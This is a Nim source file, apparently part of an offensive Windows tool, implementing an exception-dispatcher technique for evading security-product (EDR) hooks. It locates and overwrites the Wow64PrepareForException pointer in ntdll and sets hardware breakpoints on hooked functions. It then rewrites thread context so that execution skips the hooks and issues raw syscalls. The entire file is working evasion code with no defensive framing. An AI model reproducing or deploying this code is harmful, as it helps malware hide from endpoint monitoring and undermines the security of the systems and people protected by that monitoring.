#═══════════════════════════════════════════════════════════════
# EXCEPTION DISPATCHER BYPASS (KiUserExceptionDispatcher Step-Over)
#═══════════════════════════════════════════════════════════════

when USE_EXCEPTION_DISPATCHER:
  # Exception handling structures for early interception
  type
    M128A {.pure.} = object
      Low: uint64
      High: int64

    EXCEPTION_RECORD {.pure.} = object
      ExceptionCode: DWORD
      ExceptionFlags: DWORD
      ExceptionRecord: ptr EXCEPTION_RECORD
      ExceptionAddress: PVOID
      NumberParameters: DWORD
      ExceptionInformation: array[15, ULONG_PTR]

    CONTEXT_AMD64 {.pure.} = object
      P1Home: uint64
      P2Home: uint64
      P3Home: uint64
      P4Home: uint64
      P5Home: uint64
      P6Home: uint64
      ContextFlags: DWORD
      MxCsr: DWORD
      SegCs: WORD
      SegDs: WORD
      SegEs: WORD
      SegFs: WORD
      SegGs: WORD
      SegSs: WORD
      EFlags: DWORD
      Dr0: uint64
      Dr1: uint64
      Dr2: uint64
      Dr3: uint64
      Dr6: uint64
      Dr7: uint64
      Rax: uint64
      Rcx: uint64
      Rdx: uint64
      Rbx: uint64
      Rsp: uint64
      Rbp: uint64
      Rsi: uint64
      Rdi: uint64
      R8: uint64
      R9: uint64
      R10: uint64
      R11: uint64
      R12: uint64
      R13: uint64
      R14: uint64
      R15: uint64
      Rip: uint64
      FltSave: array[512, byte]
      VectorRegister: array[26, M128A]
      VectorControl: uint64
      DebugControl: uint64
      LastBranchToRip: uint64
      LastBranchFromRip: uint64
      LastExceptionToRip: uint64
      LastExceptionFromRip: uint64

    ANSI_STRING {.pure.} = object
      Length: uint16
      MaximumLength: uint16
      Buffer: ptr char

  # Constants
  const
    STATUS_SINGLE_STEP = 0x80000004'i32
    CONTEXT_DEBUG_REGISTERS = 0x00000010'i32

  # Global state for exception dispatcher
  var
    wow64PrepareForExceptionPtr: pointer = nil
    exceptionDispatcherHooked: bool = false

  # Forward declarations for syscalls
  proc NtContinue(ContextRecord: ptr CONTEXT_AMD64, TestAlert: BOOLEAN): NTSTATUS {.stdcall, dynlib: "ntdll", importc.}
  proc RtlCaptureContext(ContextRecord: ptr CONTEXT_AMD64) {.stdcall, dynlib: "ntdll", importc.}

  proc findWow64PrepareForException(moduleBase: pointer): pointer =
    ## Finds the Wow64PrepareForException function pointer in ntdll's .rdata section
    ## This pointer is called by KiUserExceptionDispatcher before VEH/SEH handlers
    when defined(VERBOSE):
      echo "[*] Searching for Wow64PrepareForException pointer in ntdll"

    if moduleBase == nil:
      return nil

    # Parse PE headers
    let dosHeader = cast[ptr IMAGE_DOS_HEADER](moduleBase)
    if dosHeader.e_magic != 0x5A4D:  # "MZ"
      when defined(VERBOSE):
        echo "[!] Invalid DOS header"
      return nil

    let ntHeaders = cast[ptr IMAGE_NT_HEADERS](cast[int](moduleBase) + dosHeader.e_lfanew)
    if ntHeaders.Signature != 0x00004550:  # "PE\0\0"
      when defined(VERBOSE):
        echo "[!] Invalid PE signature"
      return nil

    # Find .rdata section (read-only data where Wow64PrepareForException lives)
    let firstSection = cast[ptr IMAGE_SECTION_HEADER](cast[int](ntHeaders) + sizeof(IMAGE_NT_HEADERS))
    var rdataSection: ptr IMAGE_SECTION_HEADER = nil

    for i in 0..<int(ntHeaders.FileHeader.NumberOfSections):
      let section = cast[ptr IMAGE_SECTION_HEADER](cast[int](firstSection) + i * sizeof(IMAGE_SECTION_HEADER))
      var sectionName = ""
      for j in 0..<8:
        if section.Name[j] != 0:
          sectionName.add(char(section.Name[j]))

      if sectionName == ".rdata":
        rdataSection = section
        when defined(VERBOSE):
          echo &"[+] Found .rdata section at RVA: {section.VirtualAddress:#x}, size: {section.Misc.VirtualSize}"
        break

    if rdataSection == nil:
      when defined(VERBOSE):
        echo "[!] .rdata section not found"
      return nil

    # Search for "Wow64PrepareForException" ANSI_STRING and its function pointer
    let rdataStart = cast[pointer](cast[int](moduleBase) + rdataSection.VirtualAddress)
    let rdataEnd = cast[int](rdataStart) + int(rdataSection.Misc.VirtualSize)

    var currentPos = cast[int](rdataStart)
    let targetName = "Wow64PrepareForException"
    let targetLength = uint16(targetName.len)

    while currentPos < rdataEnd - 100:  # Leave room for structure
      let potentialAnsiString = cast[ptr ANSI_STRING](currentPos)

      # Check if this looks like an ANSI_STRING for our target
      if potentialAnsiString.Length == targetLength and
         potentialAnsiString.MaximumLength == targetLength + 1 and
         potentialAnsiString.Buffer != nil:

        # Verify the buffer points to valid memory in .rdata
        let bufferAddr = cast[int](potentialAnsiString.Buffer)
        if bufferAddr >= cast[int](moduleBase) and bufferAddr < rdataEnd:
          # Compare the string
          var matches = true
          for i in 0..<int(targetLength):
            let charPtr = cast[ptr char](cast[int](potentialAnsiString.Buffer) + i)
            if charPtr[] != targetName[i]:
              matches = false
              break

          if matches:
            # Found the ANSI_STRING! The function pointer should be next (8 bytes after)
            let functionPtrAddr = cast[ptr pointer](currentPos + sizeof(ANSI_STRING))
            when defined(VERBOSE):
              echo &"[+] Found Wow64PrepareForException ANSI_STRING at: {currentPos:#x}"
              echo &"[+] Function pointer location: {cast[int](functionPtrAddr):#x}"
              echo &"[+] Current function pointer value: {cast[int](functionPtrAddr[]):#x}"
            return functionPtrAddr

      currentPos += 8  # Advance by pointer size

    when defined(VERBOSE):
      echo "[!] Wow64PrepareForException pointer not found"
    return nil

  proc exceptionHandler(exceptionRecord: ptr EXCEPTION_RECORD, contextRecord: ptr CONTEXT_AMD64): pointer {.stdcall.} =
    ## Early exception handler that intercepts before VEH/SEH
    ## Modifies context to step over EDR hooks and execute raw syscalls
    when defined(VERBOSE):
      echo &"[*] Exception handler called: Code=0x{exceptionRecord.ExceptionCode:08x}, RIP=0x{contextRecord.Rip:016x}, Dr0=0x{contextRecord.Dr0:016x}"

    # Check if this is a single-step exception from our hardware breakpoint
    if exceptionRecord.ExceptionCode == STATUS_SINGLE_STEP:
      # Verify RIP is at our breakpoint (Dr0)
      if contextRecord.Rip == contextRecord.Dr0:
        when defined(VERBOSE):
          echo &"[*] Hardware breakpoint hit at 0x{contextRecord.Rip:016x}"

        # Find the syscall number and syscall instruction address
        let funcAddr = contextRecord.Rip - 3  # Breakpoint is at +3, go back to function start

        # Look up SSN from syscallTable using the function address
        var foundSSN: DWORD = 0
        var foundSyscallAddr: uint64 = 0

        for name, info in syscallTable.pairs():
          # Check if this function address matches (within reasonable range)
          let infoAddr = cast[uint64](info.address)
          if funcAddr >= cast[uint64](GetProcAddress(GetModuleHandleA("ntdll.dll"), name)) and
             funcAddr < cast[uint64](GetProcAddress(GetModuleHandleA("ntdll.dll"), name)) + 50:
            foundSSN = info.ssn
            foundSyscallAddr = infoAddr
            when defined(VERBOSE):
              echo &"[+] Matched function: {name}, SSN: 0x{foundSSN:02x}"
            break

        if foundSSN != 0 and foundSyscallAddr != 0:
          # Clear the hardware breakpoint
          contextRecord.Dr0 = 0
          contextRecord.Dr7 = 0

          # Set RAX to SSN (syscall number)
          contextRecord.Rax = uint64(foundSSN)

          # Set RIP to syscall instruction (0x0F 0x05)
          contextRecord.Rip = foundSyscallAddr

          when defined(VERBOSE):
            echo &"[+] Context modified: RAX=0x{contextRecord.Rax:02x}, RIP=0x{contextRecord.Rip:016x}"

          # Resume execution with modified context (bypass the hook!)
          discard NtContinue(contextRecord, 0)

    return nil  # Let other handlers process if we didn't handle it

  proc hookExceptionDispatcher(): bool =
    ## Hooks Wow64PrepareForException to intercept exceptions before VEH/SEH
    if exceptionDispatcherHooked:
      return true

    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0:
      when defined(VERBOSE):
        echo "[!] Failed to get ntdll handle"
      return false

    # Find the Wow64PrepareForException function pointer
    wow64PrepareForExceptionPtr = findWow64PrepareForException(cast[pointer](ntdll))
    if wow64PrepareForExceptionPtr == nil:
      when defined(VERBOSE):
        echo "[!] Failed to find Wow64PrepareForException pointer"
      return false

    when defined(VERBOSE):
      echo &"[+] Wow64PrepareForException pointer at: {cast[int](wow64PrepareForExceptionPtr):#x}"

    # Change memory protection to read-write
    var oldProtect: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), PAGE_READWRITE, addr oldProtect) == 0:
      when defined(VERBOSE):
        echo "[!] Failed to change memory protection"
      return false

    # Write our exception handler address to the pointer
    cast[ptr pointer](wow64PrepareForExceptionPtr)[] = cast[pointer](exceptionHandler)

    # Restore original protection
    var dummy: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), oldProtect, addr dummy) == 0:
      when defined(VERBOSE):
        echo "[!] Failed to restore memory protection"
      return false

    exceptionDispatcherHooked = true
    when defined(VERBOSE):
      echo "[+] Exception dispatcher hooked successfully"

    return true

  proc unhookExceptionDispatcher(): bool =
    ## Restores the original Wow64PrepareForException pointer
    if not exceptionDispatcherHooked or wow64PrepareForExceptionPtr == nil:
      return true

    var oldProtect: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), PAGE_READWRITE, addr oldProtect) == 0:
      return false

    # Clear the pointer (set to NULL)
    cast[ptr pointer](wow64PrepareForExceptionPtr)[] = nil

    var dummy: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), oldProtect, addr dummy) == 0:
      return false

    exceptionDispatcherHooked = false
    when defined(VERBOSE):
      echo "[+] Exception dispatcher unhooked"

    return true

  proc setHardwareBreakpoint(address: uint64): bool =
    ## Sets a hardware breakpoint at the specified address using debug registers
    when defined(VERBOSE):
      echo &"[*] Setting hardware breakpoint at: 0x{address:016x}"

    # Capture current thread context
    var context: CONTEXT_AMD64
    zeroMem(addr context, sizeof(context))
    context.ContextFlags = CONTEXT_DEBUG_REGISTERS

    RtlCaptureContext(addr context)

    # Set Dr0 to the breakpoint address (hooked function at +3 offset)
    context.Dr0 = address

    # Set Dr7 to enable Dr0 breakpoint (bit 0 = 1)
    context.Dr7 = 0x00000001'u64

    when defined(VERBOSE):
      echo &"[+] Hardware breakpoint configured: Dr0=0x{context.Dr0:016x}, Dr7=0x{context.Dr7:016x}"

    # Apply the context (this will trigger the breakpoint on next access)
    let status = NtContinue(addr context, 0)
    if status != 0:
      when defined(VERBOSE):
        echo &"[!] NtContinue failed: 0x{status:08x}"
      return false

    return true

  proc enableExceptionDispatcherForSyscall(syscallName: string): bool =
    ## Enables exception-based bypass for a specific syscall
    ## Sets hardware breakpoint at the hooked location (+3 offset where inline hooks are)
    if not syscallTable.hasKey(syscallName):
      when defined(VERBOSE):
        echo &"[!] Syscall {syscallName} not in table"
      return false

    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0:
      return false

    let funcAddr = cast[uint64](GetProcAddress(ntdll, syscallName))
    if funcAddr == 0:
      return false

    # Check if function is hooked at offset +3 (typical inline hook location)
    let hookAddr = funcAddr + 3
    let opcode = cast[ptr byte](hookAddr)[]

    if opcode != 0xE9:  # JMP instruction
      when defined(VERBOSE):
        echo &"[*] {syscallName} not hooked at +3 (opcode: 0x{opcode:02x})"
      return true  # Not hooked, no need for breakpoint

    when defined(VERBOSE):
      echo &"[+] Detected hook in {syscallName} at 0x{hookAddr:016x}"

    # Set hardware breakpoint at the hook location
    return setHardwareBreakpoint(hookAddr)

